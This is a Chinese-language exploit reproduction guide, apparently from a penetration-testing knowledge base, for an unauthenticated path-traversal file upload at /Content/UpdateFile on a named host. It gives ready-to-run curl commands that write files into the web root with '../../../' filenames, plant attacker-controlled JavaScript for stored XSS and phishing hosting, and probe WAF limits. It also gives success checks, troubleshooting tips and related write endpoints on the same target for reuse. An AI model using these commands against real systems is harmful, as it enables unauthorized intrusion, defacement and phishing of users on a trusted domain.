# /Content/UpdateFile 无鉴权任意文件写入（filename 路径穿越）

## 前置条件
- 无需任何账号 / 登录态 / token / Cookie（接口完全无鉴权）
- 目标为 ASP.NET Core + 上游 nginx 反代（示例落盘根 D:\...\wwwroot）
- web 根目录下 files\ 可公开读取（静态目录）
- 扩展名白名单：.config / .cshtml / .json / .js / .svg / .xlsx / .csv

## 入口
POST /Content/UpdateFile（multipart/form-data，文件字段名 file）

## 复现命令（TARGET 换成目标，示例 https://mgapi.keledge.com）
```bash
TARGET="https://mgapi.keledge.com"
TS=$(date +%s)

# 1) 无鉴权上传 + 3 级 ../ 穿越（把文件写到 web 根 files\）
printf '{"marker":"td_%s"}' "$TS" > probe.json
curl -sk -A "Mozilla/5.0" -X POST "$TARGET/Content/UpdateFile" \
  -F "file=@probe.json;filename=../../../td_$TS.json"
# 成功判据：HTTP 200 {"Success":true,"Code":200,"Description":"上传文件成功,马上更新资源状态。请等待！"}

# 2) 穿越落盘后公开读取（确证真的写进了 web 根）
curl -sk "$TARGET/files/td_$TS.json"
# 成功判据：HTTP 200，body 回显上一步的 marker 内容（落到了 wwwroot\files\）

# 3) 写受信内容（存储型 XSS / 钓鱼托管，扩展名用白名单内的 .js/.svg/.json）
curl -sk -X POST "$TARGET/Content/UpdateFile" \
  -F "file=@payload.js;filename=../../../poc_$TS.js"
curl -sk "$TARGET/files/poc_$TS.js"   # 200 返回受控 JS，同源托管

# 4) 边界探测：4 级 ../ 触发 WAF
curl -sk -X POST "$TARGET/Content/UpdateFile" \
  -F "file=@probe.json;filename=../../../../x.json"
# 期望：HTTP 404（nginx 错误页，WAF 拦截）→ 穿越上限 = wwwroot\files\

# 5) 1 级 ../ 失败并泄露落盘公式
curl -sk -X POST "$TARGET/Content/UpdateFile" \
  -F "file=@probe.json;filename=../a.json"
# 期望：{"Success":false,"Code":21,"Description":"Could not find a part of the path 'D:\...\wwwroot\files\net-export\<ts>-..\a.temp.file'"}
# 泄露：落盘公式 = base + {ts}-{filename}.temp.file（先写 .temp.file 临时态再改名）
```

## 判据（有回显才算成立）
- Success=true 且随后 GET /files/<name> 能 200 回显上传内容 → 穿越写文件真实生效
- 3 级 ../ 可用；4 级起被上游 nginx/WAF 404（keledge 系统一规律，见 KB id=571）
- 1 级 ../ 报 Code:21 属正常（落盘目录 {ts}-.. 不存在），不等于穿越失败
- .cshtml 落盘后 GET 返回原始 Razor 源码（如 <h1>@DateTime.Now</h1>），未编译执行 → 无 Razor 运行时编译面，不能直接 getshell
- .config 被静态服务拦截（GET 404）；.js/.svg/.json 可正常托管 → 存储型 XSS/钓鱼面

## 影响面与限制
- 能向 web 根 wwwroot\files\ 写内容完全可控的 .js/.svg/.json → 受信域存储型 XSS / 钓鱼托管
- 无命令执行型扩展名；穿越上限固定为 wwwroot\files\，不能覆盖系统文件或拿 RCE

## 常见失败原因
- 用了 4 级及以上 ../ → 上游 WAF 404，降到 3 级
- 扩展名不在白名单（.config/.cshtml/.json/.js/.svg/.xlsx/.csv）会被拒
- 期望 .cshtml/.config 执行/读取时得到的是源码返回或 404，这是正常现象，别当失败
- 目标换 IP 后先确认 /Content/UpdateFile 可达（必要时 --resolve 并禁本地代理）

## 同族写入点（同靶标，供横向复用）
- /Content/ImportByFragmentUpload：md5 字段路径穿越 + 无鉴权追加写，.bin 硬编码后缀（KB id=556）
- /DataFile/Upload：未授权任意上传，sourceFileIsEncrypted 客户端可控（KB id=554）
- /Settlement/Export：SettlementObjectName 路径穿越写文件，需管理员 JWT（KB id=567）